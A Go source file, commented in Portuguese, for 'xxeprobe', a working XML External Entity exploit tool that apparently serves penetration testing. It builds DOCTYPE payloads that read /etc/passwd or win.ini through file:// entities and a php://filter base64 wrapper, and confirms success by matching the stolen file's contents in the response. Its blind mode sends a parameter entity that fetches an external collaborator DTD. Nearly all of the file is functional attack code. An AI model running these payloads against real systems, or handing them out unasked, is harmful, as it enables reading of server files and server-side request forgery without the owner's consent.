// xxeprobe — XML External Entity genérico. Prova in-band pela assinatura do
// arquivo lido (ex. root:...:0:0: do /etc/passwd), nunca por "deu erro". Suporta
// template do usuário (marcador &XXE;) e modo cego via OOB (-oob). Nunca envia
// billion laughs / expansão de entidade (DoS) — isso é destrutivo.
package main

import (
	"context"
	"crypto/tls"
	"flag"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"regexp"
	"strings"
	"time"
)

const (
	toolName     = "xxeprobe"
	agentePadrao = "xxeprobe"
)

type listaFlag []string

func (l *listaFlag) String() string { return strings.Join(*l, ", ") }
func (l *listaFlag) Set(v string) error {
	if v = strings.TrimSpace(v); v != "" {
		*l = append(*l, v)
	}
	return nil
}

type opcoes struct {
	url      string
	metodo   string
	ctype    string
	data     string
	field    string
	arquivo  string
	oob      string
	headers  listaFlag
	cookie   string
	ua       string
	timeout  time.Duration
	insecure bool
}

func uso() {
	fmt.Fprint(os.Stderr, `xxeprobe — XML External Entity (prova pela assinatura do arquivo)

MÉTODO
  In-band: injeta DOCTYPE com entidade externa (file://) e confirma SÓ quando a
  assinatura do arquivo aparece na resposta (/etc/passwd: root:...:0:0: ;
  win.ini: [fonts]/[extensions]). Se -data trouxer um template XML, a entidade
  &XXE; é injetada no lugar do marcador &XXE; ; senão tenta envelopes genéricos
  (funciona em endpoints que ecoam o XML). Cego: com -oob dispara busca externa
  e avisa para conferir o colaborador. Nunca manda expansão de entidade (DoS).

USO
  xxeprobe -u https://alvo/api/xml
  xxeprobe -u https://alvo/import -data '<pedido><nome>&XXE;</nome></pedido>'
  xxeprobe -u https://alvo/import -field manifest -data '<manifest><device>&XXE;</device></manifest>'
  xxeprobe -u https://alvo/api -arquivo /etc/passwd -json
  xxeprobe -u https://alvo/api -oob http://SEU-OOB/xxe

OPÇÕES
  -u         endpoint que recebe XML
  -m         método (padrão POST)
  -ct        Content-Type (padrão application/xml; vira urlencoded com -field)
  -data      template XML com marcador &XXE; (opcional)
  -field     envia o payload neste campo de formulário (urlencoded) em vez de corpo cru
  -arquivo   arquivo a ler (padrão: /etc/passwd e c:\windows\win.ini)
  -oob       URL do colaborador p/ XXE cego (http://host/path)
  -H         header extra, repetível
  -cookie    atalho para header Cookie
  -ua        User-Agent (padrão xxeprobe)
  -timeout   timeout por requisição (padrão 15s)
  -k         não valida certificado TLS
  -json      NDJSON em stdout (ver ../EVENTOS.md)
`)
}

type alvoArquivo struct {
	caminho string
	re      *regexp.Regexp
	rotulo  string
}

func main() {
	var o opcoes
	flag.Usage = uso
	flag.StringVar(&o.url, "u", "", "endpoint que recebe XML")
	flag.StringVar(&o.metodo, "m", "POST", "método HTTP")
	flag.StringVar(&o.ctype, "ct", "application/xml", "Content-Type")
	flag.StringVar(&o.data, "data", "", "template XML com marcador &XXE;")
	flag.StringVar(&o.field, "field", "", "envia o payload neste campo de formulário (urlencoded) em vez de corpo XML cru")
	flag.StringVar(&o.arquivo, "arquivo", "", "arquivo a ler")
	flag.StringVar(&o.oob, "oob", "", "URL do colaborador p/ XXE cego")
	flag.Var(&o.headers, "H", "header extra (repetível)")
	flag.StringVar(&o.cookie, "cookie", "", "atalho para header Cookie")
	flag.StringVar(&o.ua, "ua", agentePadrao, "User-Agent")
	flag.DurationVar(&o.timeout, "timeout", 15*time.Second, "timeout por requisição")
	flag.BoolVar(&o.insecure, "k", false, "não validar certificado TLS")
	jsonFlag := flag.Bool("json", false, "saída NDJSON")
	flag.Parse()
	setupJSON(*jsonFlag)

	if strings.TrimSpace(o.url) == "" {
		uso()
		os.Exit(2)
	}
	inicio := time.Now()
	emit("begin", evt{"v": 1, "argv": os.Args[1:], "start": inicio.UTC().Format(time.RFC3339), "target": o.url})

	alvos := alvosPadrao()
	if o.arquivo != "" {
		alvos = []alvoArquivo{{o.arquivo, regexp.MustCompile(regexp.QuoteMeta(filtroLinha(o.arquivo))), o.arquivo}}
	}

	cli := novoCliente(&o)
	achou := false

	// --- In-band file read ---
	for _, af := range alvos {
		if provaInBand(cli, &o, af) {
			achou = true
			break
		}
	}

	// --- Cego (OOB) ---
	if o.oob != "" {
		enviarOOB(cli, &o)
	}

	emit("end", evt{"ok": true, "count": jsonCount(), "dur_ms": time.Since(inicio).Milliseconds()})
	flushJSON()
	if !achou {
		os.Exit(1)
	}
}

func alvosPadrao() []alvoArquivo {
	return []alvoArquivo{
		{"/etc/passwd", regexp.MustCompile(`root:.*:0:0:`), "/etc/passwd (Linux)"},
		{"c:/windows/win.ini", regexp.MustCompile(`(?i)\[(fonts|extensions)\]|16-bit app support`), "win.ini (Windows)"},
	}
}

// filtroLinha dá um trecho esperado para um arquivo customizado (sem assinatura
// conhecida, usa o próprio nome como fraca âncora — o operador confirma).
func filtroLinha(arq string) string {
	base := arq
	if i := strings.LastIndexAny(arq, `/\`); i >= 0 {
		base = arq[i+1:]
	}
	return base
}

func provaInBand(cli *http.Client, o *opcoes, af alvoArquivo) bool {
	for _, p := range payloadsInBand(o.data, af.caminho) {
		status, body, err := enviar(cli, o, p.xml)
		if err != nil {
			msg("erro: " + err.Error())
			continue
		}
		emit("http", evt{"url": o.url, "status": status, "method": strings.ToUpper(o.metodo)})
		if af.re.Match(body) {
			trecho := primeiraLinhaCasada(af.re, body)
			emit("finding", evt{
				"ftype": "xxe-file-read", "sev": "crit", "title": "XXE — leitura de arquivo (in-band)",
				"url":    o.url,
				"detail": fmt.Sprintf("payload %s leu %s: a resposta trouxe a assinatura do arquivo (%q). XXE confirmado — leitura arbitrária de arquivos, SSRF e possivelmente RCE (expect://).", p.rotulo, af.rotulo, trecho),
				"valor":  af.caminho,
			})
			if !jsonOut {
				fmt.Printf("[CRIT] XXE file-read %s via %s — %q\n", af.rotulo, p.rotulo, trecho)
			}
			return true
		}
	}
	return false
}

type payload struct {
	rotulo string
	xml    string
}

func payloadsInBand(template, caminho string) []payload {
	uri := "file://" + caminho
	if !strings.HasPrefix(caminho, "/") {
		uri = "file:///" + strings.TrimPrefix(caminho, "/")
	}
	doctype := fmt.Sprintf(`<!DOCTYPE r [<!ENTITY xxe SYSTEM "%s">]>`, uri)
	var out []payload
	if strings.Contains(template, "&XXE;") {
		// injeta no template do usuário: prepende DOCTYPE e troca o marcador
		corpo := strings.Replace(template, "&XXE;", "&xxe;", 1)
		corpo = garanteDoctype(corpo, doctype)
		out = append(out, payload{"template-usuário", corpo})
		return out
	}
	// envelopes genéricos (endpoints que ecoam o XML parseado)
	for _, raiz := range []string{"r", "root", "data", "x", "foo", "root xmlns=\"\""} {
		tag := strings.Fields(raiz)[0]
		dt := strings.Replace(doctype, "r [", tag+" [", 1)
		out = append(out, payload{"envelope <" + tag + ">", fmt.Sprintf(`<?xml version="1.0"?>%s<%s>&xxe;</%s>`, dt, tag, tag)})
	}
	// php filter wrapper (base64, para arquivos que quebram o parser XML)
	phpuri := "php://filter/convert.base64-encode/resource=" + caminho
	dtp := fmt.Sprintf(`<!DOCTYPE r [<!ENTITY xxe SYSTEM "%s">]>`, phpuri)
	out = append(out, payload{"php-filter-base64", fmt.Sprintf(`<?xml version="1.0"?>%s<r>&xxe;</r>`, dtp)})
	return out
}

func garanteDoctype(corpo, doctype string) string {
	corpo = strings.TrimSpace(corpo)
	if strings.HasPrefix(corpo, "<?xml") {
		if i := strings.Index(corpo, "?>"); i >= 0 {
			return corpo[:i+2] + doctype + corpo[i+2:]
		}
	}
	return `<?xml version="1.0"?>` + doctype + corpo
}

func enviarOOB(cli *http.Client, o *opcoes) {
	// parameter entity que busca um DTD externo (XXE cego clássico)
	dtd := fmt.Sprintf(`<?xml version="1.0"?><!DOCTYPE r [<!ENTITY %% ext SYSTEM "%s">%%ext;]><r>oob</r>`, o.oob)
	status, _, err := enviar(cli, o, dtd)
	if err != nil {
		msg("OOB: erro ao enviar: " + err.Error())
		return
	}
	emit("http", evt{"url": o.url, "status": status, "method": strings.ToUpper(o.metodo)})
	emit("finding", evt{
		"ftype": "xxe-oob-enviado", "sev": "info", "title": "XXE cego: sonda OOB enviada",
		"url":    o.url,
		"detail": fmt.Sprintf("payload de XXE cego apontando para %s foi enviado (status %d). Confirme no seu colaborador OOB se houve requisição de entrada — só então é XXE confirmado.", o.oob, status),
	})
	if !jsonOut {
		fmt.Printf("[info] OOB enviado para %s (status %d) — confira o colaborador\n", o.oob, status)
	}
}

func enviar(cli *http.Client, o *opcoes, corpo string) (int, []byte, error) {
	ctx, cancel := context.WithTimeout(context.Background(), o.timeout)
	defer cancel()
	ctype := o.ctype
	if o.field != "" {
		// Embrulha o payload num campo de formulário: endpoints que recebem o XML
		// como um parâmetro POST (ex.: manifest=<xml>), não como corpo cru.
		corpo = url.Values{o.field: {corpo}}.Encode()
		if ctype == "application/xml" { // só troca o default; respeita -ct explícito
			ctype = "application/x-www-form-urlencoded"
		}
	}
	req, err := http.NewRequestWithContext(ctx, strings.ToUpper(o.metodo), o.url, strings.NewReader(corpo))
	if err != nil {
		return 0, nil, err
	}
	req.Header.Set("User-Agent", o.ua)
	req.Header.Set("Content-Type", ctype)
	if o.cookie != "" {
		req.Header.Set("Cookie", o.cookie)
	}
	for _, h := range o.headers {
		if i := strings.IndexByte(h, ':'); i > 0 {
			req.Header.Set(strings.TrimSpace(h[:i]), strings.TrimSpace(h[i+1:]))
		}
	}
	resp, err := cli.Do(req)
	if err != nil {
		return 0, nil, err
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(io.LimitReader(resp.Body, 2<<20))
	return resp.StatusCode, b, nil
}

func primeiraLinhaCasada(re *regexp.Regexp, body []byte) string {
	for _, linha := range strings.Split(string(body), "\n") {
		if re.MatchString(linha) {
			linha = strings.TrimSpace(linha)
			if len(linha) > 120 {
				linha = linha[:120] + "…"
			}
			return linha
		}
	}
	m := re.Find(body)
	return string(m)
}

func novoCliente(o *opcoes) *http.Client {
	tr := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: o.insecure}, Proxy: http.ProxyFromEnvironment}
	return &http.Client{Transport: tr, Timeout: o.timeout}
}

func msg(s string) {
	if jsonOut {
		emit("log", evt{"msg": s})
	} else {
		fmt.Fprintln(os.Stderr, s)
	}
}
